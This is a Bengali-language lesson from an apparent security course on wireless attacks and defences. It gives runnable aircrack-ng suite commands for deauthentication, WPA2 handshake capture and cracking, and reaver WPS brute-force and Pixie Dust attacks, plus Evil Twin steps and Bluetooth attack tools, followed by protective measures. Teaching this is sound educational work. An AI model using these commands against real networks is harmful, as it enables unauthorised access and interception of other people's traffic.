# ক্লাস ১৩: ওয়্যারলেস নেটওয়ার্ক সিকিউরিটি 📡

## 📌 এই ক্লাসে যা শিখবেন

- WiFi প্রোটোকল ও এনক্রিপশন
- WiFi হ্যাকিং মেথডলজি
- WPA/WPA2 ক্র্যাকিং
- Evil Twin ও Rogue AP
- ব্লুটুথ সিকিউরিটি
- ওয়্যারলেস প্রতিরক্ষা

---

## ১. WiFi সিকিউরিটি প্রোটোকল

| প্রোটোকল        | এনক্রিপশন    | নিরাপত্তা                        |
| --------------- | ------------ | -------------------------------- |
| WEP             | RC4          | ❌ সম্পূর্ণ ভাঙা, মিনিটে ক্র্যাক |
| WPA             | TKIP         | ⚠️ দুর্বল                        |
| WPA2-PSK        | AES/CCMP     | ✅ ভালো (কিন্তু ক্র্যাকযোগ্য)    |
| WPA2-Enterprise | AES + RADIUS | ✅ সবচেয়ে সিকিউর                |
| WPA3            | SAE          | ✅ সর্বাধুনিক                    |

---

## ২. WiFi হ্যাকিং — Aircrack-ng Suite

### প্রস্তুতি

```bash
# ওয়্যারলেস অ্যাডাপ্টার চেক
iwconfig
airmon-ng

# মনিটর মোড চালু
sudo airmon-ng start wlan0

# প্রসেস কিল (interference এড়াতে)
sudo airmon-ng check kill
```

### নেটওয়ার্ক স্ক্যান

```bash
# সব WiFi নেটওয়ার্ক দেখুন
sudo airodump-ng wlan0mon

# নির্দিষ্ট নেটওয়ার্ক টার্গেট
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon
# -c = channel
# --bssid = AP MAC
# -w = output file
```

### WPA2 Handshake ক্যাপচার ও ক্র্যাক

```bash
# Step 1: Deauth attack (ক্লায়েন্ট disconnect করান)
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF wlan0mon

# Step 2: Handshake ক্যাপচার হবে (WPA handshake দেখাবে)

# Step 3: Wordlist দিয়ে ক্র্যাক
aircrack-ng capture-01.cap -w /usr/share/wordlists/rockyou.txt

# Step 4: Hashcat দিয়ে (GPU — দ্রুত!)
# প্রথমে hccapx ফরম্যাটে convert
cap2hccapx capture-01.cap capture.hccapx
hashcat -m 22000 capture.hccapx /usr/share/wordlists/rockyou.txt
```

---

## ৩. Evil Twin Attack

```
Evil Twin = আসল WiFi এর মতো নকল WiFi তৈরি

ধাপ:
১. আসল AP স্ক্যান করুন
২. একই SSID ও চ্যানেলে নকল AP তৈরি করুন
৩. আসল AP তে Deauth attack করুন
৪. ইউজাররা নকল AP তে কানেক্ট হবে
৫. ট্রাফিক ক্যাপচার করুন

টুলস: Fluxion, hostapd-mana, WiFi-Pumpkin
```

---

## ৪. WPS Attack

```bash
# WPS enabled AP খুঁজুন
wash -i wlan0mon

# WPS PIN brute force
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -v
# Pixie Dust attack (দ্রুত)
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -K 1
```

---

## ৫. ব্লুটুথ সিকিউরিটি

```
আক্রমণ:
├── BlueBorne — রিমোট কোড এক্সিকিউশন
├── BlueJacking — অবাঞ্ছিত মেসেজ পাঠানো
├── BlueSnarfing — ডেটা চুরি
└── KNOB Attack — এনক্রিপশন দুর্বল করা

টুলস:
├── hcitool scan → ব্লুটুথ ডিভাইস স্ক্যান
├── btlejack → BLE হ্যাকিং
└── Ubertooth → ব্লুটুথ স্নিফিং হার্ডওয়্যার
```

---

## ৬. ওয়্যারলেস প্রতিরক্ষা

```
সুরক্ষা ব্যবস্থা:
├── WPA3 ব্যবহার করুন
├── শক্তিশালী পাসওয়ার্ড (১২+ ক্যারেক্টার, মিশ্র)
├── WPS বন্ধ করুন
├── MAC Filtering (সীমিত সুরক্ষা)
├── SSID হাইড করুন (সীমিত সুরক্ষা)
├── Guest নেটওয়ার্ক আলাদা রাখুন
├── ফার্মওয়্যার আপডেট রাখুন
└── WIDS (Wireless IDS) ব্যবহার করুন
```

---

## ✅ চেকলিস্ট

- [ ] WiFi সিকিউরিটি প্রোটোকল জানি
- [ ] Aircrack-ng ব্যবহার করতে পারি
- [ ] WPA2 handshake ক্যাপচার ও ক্র্যাক বুঝি
- [ ] Evil Twin আক্রমণ বুঝি
- [ ] ওয়্যারলেস সুরক্ষা ব্যবস্থা জানি

---

[⬅️ আগের ক্লাস](class-12.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ১৪ — নেটওয়ার্ক স্ক্যানিং ও এনিউমারেশন](class-14.md)
